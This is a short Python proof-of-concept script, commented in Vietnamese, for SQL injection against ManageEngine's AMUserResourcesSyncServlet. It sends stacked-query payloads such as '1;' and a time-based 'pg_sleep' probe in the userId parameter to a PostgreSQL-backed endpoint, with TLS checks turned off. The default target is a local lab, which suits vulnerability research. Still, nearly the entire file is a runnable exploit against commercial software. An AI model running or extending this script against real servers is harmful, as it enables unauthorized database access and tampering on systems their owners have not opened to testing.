#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
PoC co ban cho AMUserResourcesSyncServlet.

Thu gui mot payload stacked-query don gian. Neu userId=1; thi cau SELECT goc
ket thuc som va cau lenh rong phia sau van duoc gui toi PostgreSQL.

Chay tu repo root:
    python ManageEngine/linux/poc/me_basic_poc.py
    python ManageEngine/linux/poc/me_basic_poc.py --userId "1;SELECT pg_sleep(2);--"
"""

import argparse
import time

import httpx


ENDPOINT = "/servlet/AMUserResourcesSyncServlet"


def main():
    parser = argparse.ArgumentParser(description="Basic ManageEngine SQLi PoC")
    parser.add_argument(
        "-t", "--target", default="https://127.0.0.1:8443",
        help="Base URL cua lab (default: https://127.0.0.1:8443)",
    )
    parser.add_argument(
        "--userId", default="1;",
        help="Gia tri userId. Payload mac dinh '1;' de kiem tra stacked query.",
    )
    parser.add_argument("--mas-range", default="1", help="Gia tri ForMasRange")
    parser.add_argument("--proxy", help="Vi du http://127.0.0.1:8080")
    args = parser.parse_args()

    url = args.target.rstrip("/") + ENDPOINT
    params = {
        "ForMasRange": args.mas_range,
        "userId": args.userId,
    }

    with httpx.Client(verify=False, timeout=30, proxy=args.proxy) as client:
        start = time.monotonic()
        response = client.get(url, params=params)
        elapsed = time.monotonic() - start

    print(f"[*] GET {url}")
    print(f"[*] userId = {args.userId!r}")
    print(f"[+] HTTP {response.status_code} in {elapsed:.2f}s")
    print(f"[+] Content-Type: {response.headers.get('Content-Type')}")
    print("[+] Body:")
    print(response.text if response.text else "(empty)")

    if args.userId.strip() in {"1", "1;"}:
        print()
        print("[i] userId=1 (khong injection) phai tra ve 101 va 102.")
        print("[i] userId=1; (stacked) thuong tra ve body rong, HTTP 200.")
        print("[i] Day la hanh vi SQL error bi servlet an di, giong ban goc.")


if __name__ == "__main__":
    main()
